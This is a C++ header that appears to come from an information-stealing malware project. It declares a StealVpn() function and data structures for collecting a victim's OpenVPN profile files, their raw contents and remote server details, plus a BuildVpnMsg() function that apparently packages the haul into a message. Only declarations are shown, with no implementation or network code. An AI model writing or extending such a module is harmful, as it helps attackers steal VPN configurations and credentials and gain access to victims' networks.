#pragma once
#include <string>
#include <vector>
#include <cstdint>

struct VpnFile {
    std::string rel;  // "VPN/OpenVPN/<file>.ovpn"
    std::vector<uint8_t> data;
};

struct VpnOut {
    bool found = false;
    long nfiles = 0;
    std::vector<std::string> profiles;  // preview "OpenVPN: remote vpn.ejemplo.com 1194"
    std::vector<VpnFile> files;
    std::string summary;
};

VpnOut StealVpn();
std::string BuildVpnMsg(const VpnOut& v);
